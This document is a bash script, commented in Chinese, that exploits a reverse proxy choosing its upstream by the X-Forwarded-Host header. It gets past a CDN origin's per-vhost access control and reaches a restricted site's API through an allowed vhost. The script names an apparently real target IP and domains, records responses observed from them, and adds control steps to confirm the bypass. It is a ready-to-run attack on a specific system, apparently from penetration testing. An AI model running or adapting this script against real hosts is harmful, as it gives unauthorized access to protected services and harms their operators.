#!/usr/bin/env bash
# 源站站点级来源白名单（CDN 回源 ACL）绕过：Host=放行站点 + X-Forwarded-Host=受限站点
# 适用：源站多 vhost 共用同一个前置反代，且反代按 X-Forwarded-Host 选上游后端。
# 用法：./origin_vhost_source_acl_xfh_bypass.sh <ORIGIN_IP> <VHOST_ALLOWED> <VHOST_RESTRICTED> <PATH>
# 例  ：./origin_vhost_source_acl_xfh_bypass.sh 101.44.168.59 www.aivora.com api.aivora.com /partners/api/code

set -u
IP="${1:?ORIGIN_IP}"
HOST_OK="${2:?VHOST_ALLOWED}"
HOST_BAD="${3:?VHOST_RESTRICTED}"
PATHX="${4:-/}"

UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36"

# 通用 curl 口径：
#   --noproxy "*"      不走本机 TUN/环境代理（否则会被按 SNI 送回 CDN，假阴性第一来源）
#   --resolve          固定真实源站 IP，同时保持 SNI=Host（证书校验需要）
#   -k                 源站证书常与 vhost 不匹配
#   -sS -D -           保留响应头，Block-Event-Id / Server / Via 都是判据
CURL=(curl -sS -k --noproxy "*" -m 25 -A "$UA" -D -)

echo "== [1] 直连受限 vhost：预期 429 + 小 JSON block 页（拦在路由前，GET / 也一样） =="
"${CURL[@]}" --resolve "$HOST_BAD:443:$IP" "https://$HOST_BAD/" -o - | head -40
echo
"${CURL[@]}" --resolve "$HOST_BAD:443:$IP" "https://$HOST_BAD/$PATHX" -o - | head -40
# 判据：HTTP/1.1 429、Server: CW、Block-Event-Id: 30-clou-<...>、
#       body {"event_id":"...","error_msg":"Access denied."}
# 注意：与路径/SNI/Cookie/UA 无关；Host 带尾点仍被拒 → 判定键是 Host 头。

echo
echo "== [2] 同 IP 换放行 vhost：预期 200 + 正常业务正文，无 Via / 无 CDN 注入头 =="
"${CURL[@]}" --resolve "$HOST_OK:443:$IP" "https://$HOST_OK/" -o /tmp/ok_body.html -D /tmp/ok_hdr.txt
head -20 /tmp/ok_hdr.txt
echo "body bytes: $(wc -c < /tmp/ok_body.html)"
# 判据：200、Content-Length 为完整页面（本例 1,482,470B Next.js 首页）、无 Via / X-CCDN-*。
# 同时成立 ⇒ 不是 IP 级黑名单，且响应来自源侧而非 CDN。

echo
echo "== [3] 绕过：Host=放行 vhost + X-Forwarded-Host=受限 vhost，路径打受限站点的 API =="
"${CURL[@]}" --resolve "$HOST_OK:443:$IP" \
  -H "X-Forwarded-Host: $HOST_BAD" \
  "https://$HOST_OK$PATHX" -o - | head -40
# 判据：200 + 受限站点应用的真实响应体（本例 /partners/api/code → 75B {"msg":"操作成功","code":200,"data":"<captchaId>"}；
#       /partners/api/system/user/getInfo → 42B {"code":40100,"msg":"Token cannot be empty"}）。
# 稳定性：同法连打 2 次以上，响应体逐字节一致（sha1 相同）。

echo
echo "== [4] 边界对照：同一绕过通道打 WAF 已知敏感路径，预期仍被拦 =="
"${CURL[@]}" --resolve "$HOST_OK:443:$IP" \
  -H "X-Forwarded-Host: $HOST_BAD" \
  "https://$HOST_OK/actuator/env" -o - | head -20
# 判据：429 + text/html 中文拦截页（本例 3013B「您的请求疑似攻击行为」、Block-Event-Id 09-clou-*）
# ⇒ 只绕过了站点来源 ACL，WAF 的 URI 规则仍全局生效，别把结论写成「WAF 整体失效」。

echo
echo "== [5] 证伪对照（可选，二分上游是谁在选） =="
# a) 删掉 XFH，打同一个 API 路径 → 应回到放行站点自己的应用（本例 Next.js 307 跳转）
"${CURL[@]}" --resolve "$HOST_OK:443:$IP" "https://$HOST_OK$PATHX" -o - | head -8
# b) 保留 Host=放行站点 + XFH=受限站点，但打 www 自己的路径 → 上游应是放行站点的后端（本例 nginx 404）
# 若 a/b 也返回 200 + API 正文，则「XFH 决定上游」不成立，本条不适用。